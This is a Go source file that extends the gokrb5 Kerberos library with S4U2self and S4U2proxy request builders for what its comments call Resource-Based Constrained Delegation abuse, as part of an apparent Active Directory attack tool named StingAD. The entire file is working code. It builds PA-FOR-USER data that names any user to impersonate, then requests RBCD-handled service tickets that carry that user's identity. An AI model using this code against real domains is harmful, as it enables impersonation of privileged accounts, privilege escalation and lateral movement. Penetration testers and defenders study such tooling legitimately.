package messages

// S4U (MS-SFU) support: S4U2self and S4U2proxy TGS-REQ construction, used for
// Resource-Based Constrained Delegation (RBCD) abuse. Not part of upstream
// gokrb5; added for StingAD.

import (
	"bytes"
	"encoding/binary"
	"strings"

	"github.com/jcmturner/gofork/encoding/asn1"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/crypto"
	"github.com/jcmturner/gokrb5/v8/iana/keyusage"
	"github.com/jcmturner/gokrb5/v8/iana/nametype"
	"github.com/jcmturner/gokrb5/v8/iana/patype"
	"github.com/jcmturner/gokrb5/v8/types"
)

// PA_PAC_OPTIONS is not in upstream iana/patype.
const paPACOptionsType int32 = 167

// cnameInAddlTkt (bit 14) is the "cname-in-additional-ticket" KDC option that
// flags a TGS-REQ as a constrained-delegation (S4U2proxy) request.
const cnameInAddlTkt = 14

// pacOptionRBCD is the PAC option bit (index 3) requesting resource-based
// constrained delegation handling by the KDC.
var pacOptionRBCD = asn1.BitString{Bytes: []byte{0x10, 0x00, 0x00, 0x00}, BitLength: 32}

// paForUserData is MS-SFU 2.2.1 PA-FOR-USER.
type paForUserData struct {
	UserName    types.PrincipalName `asn1:"explicit,tag:0"`
	UserRealm   string              `asn1:"generalstring,explicit,tag:1"`
	Cksum       types.Checksum      `asn1:"explicit,tag:2"`
	AuthPackage string              `asn1:"generalstring,explicit,tag:3"`
}

// paPACOptionsData is MS-KILE 2.2.10 PA-PAC-OPTIONS.
type paPACOptionsData struct {
	Flags asn1.BitString `asn1:"explicit,tag:0"`
}

// newPAForUser builds a PA-FOR-USER pa-data naming the user to impersonate. The
// checksum is computed over the S4U byte array with the TGT session key (key
// usage KERB_NON_KERB_CKSUM_SALT=17), exactly as MS-SFU specifies.
func newPAForUser(impersonate, realm string, sessionKey types.EncryptionKey) (types.PAData, error) {
	user := types.NewPrincipalName(nametype.KRB_NT_PRINCIPAL, impersonate)

	// S4UByteArray = name-type (int32 LE) || name || realm || "Kerberos"
	var b bytes.Buffer
	binary.Write(&b, binary.LittleEndian, user.NameType)
	b.WriteString(strings.Join(user.NameString, ""))
	b.WriteString(realm)
	b.WriteString("Kerberos")

	et, err := crypto.GetEtype(sessionKey.KeyType)
	if err != nil {
		return types.PAData{}, err
	}
	cksum, err := et.GetChecksumHash(sessionKey.KeyValue, b.Bytes(), keyusage.KERB_NON_KERB_CKSUM_SALT)
	if err != nil {
		return types.PAData{}, err
	}

	pfu := paForUserData{
		UserName:    user,
		UserRealm:   realm,
		Cksum:       types.Checksum{CksumType: et.GetHashID(), Checksum: cksum},
		AuthPackage: "Kerberos",
	}
	v, err := asn1.Marshal(pfu)
	if err != nil {
		return types.PAData{}, err
	}
	return types.PAData{PADataType: patype.PA_FOR_USER, PADataValue: v}, nil
}

// newPAPACOptionsRBCD builds a PA-PAC-OPTIONS pa-data requesting resource-based
// constrained delegation.
func newPAPACOptionsRBCD() (types.PAData, error) {
	v, err := asn1.Marshal(paPACOptionsData{Flags: pacOptionRBCD})
	if err != nil {
		return types.PAData{}, err
	}
	return types.PAData{PADataType: paPACOptionsType, PADataValue: v}, nil
}

// NewTGSReqForS4USelf builds an S4U2self TGS-REQ: the calling service (cname)
// requests a ticket to itself on behalf of the impersonated user. The resulting
// ticket carries the impersonated user's identity.
func NewTGSReqForS4USelf(cname types.PrincipalName, kdcRealm string, c *config.Config, tgt Ticket, sessionKey types.EncryptionKey, impersonate string) (TGSReq, error) {
	a, err := tgsReq(cname, cname, kdcRealm, false, c)
	if err != nil {
		return a, err
	}
	// PA-TGS-REQ checksum is over the body; PA-FOR-USER lives in pa-data and is
	// self-protected, so it is appended after setPAData.
	if err = a.setPAData(tgt, sessionKey); err != nil {
		return a, err
	}
	pfu, err := newPAForUser(impersonate, kdcRealm, sessionKey)
	if err != nil {
		return a, err
	}
	a.PAData = append(a.PAData, pfu)
	return a, nil
}

// NewTGSReqForS4UProxy builds an S4U2proxy TGS-REQ for the target SPN, carrying
// the S4U2self ticket as the additional (evidence) ticket and requesting RBCD
// handling via PA-PAC-OPTIONS. The KDC issues a ticket to sname as the user
// embedded in the evidence ticket.
func NewTGSReqForS4UProxy(cname types.PrincipalName, kdcRealm string, c *config.Config, tgt Ticket, sessionKey types.EncryptionKey, sname types.PrincipalName, evidence Ticket) (TGSReq, error) {
	a, err := tgsReq(cname, sname, kdcRealm, false, c)
	if err != nil {
		return a, err
	}
	a.ReqBody.AdditionalTickets = []Ticket{evidence}
	types.SetFlag(&a.ReqBody.KDCOptions, cnameInAddlTkt)
	// Body (including the additional ticket and KDC options) is finalised before
	// the PA-TGS-REQ checksum is computed.
	if err = a.setPAData(tgt, sessionKey); err != nil {
		return a, err
	}
	opts, err := newPAPACOptionsRBCD()
	if err != nil {
		return a, err
	}
	a.PAData = append(a.PAData, opts)
	return a, nil
}
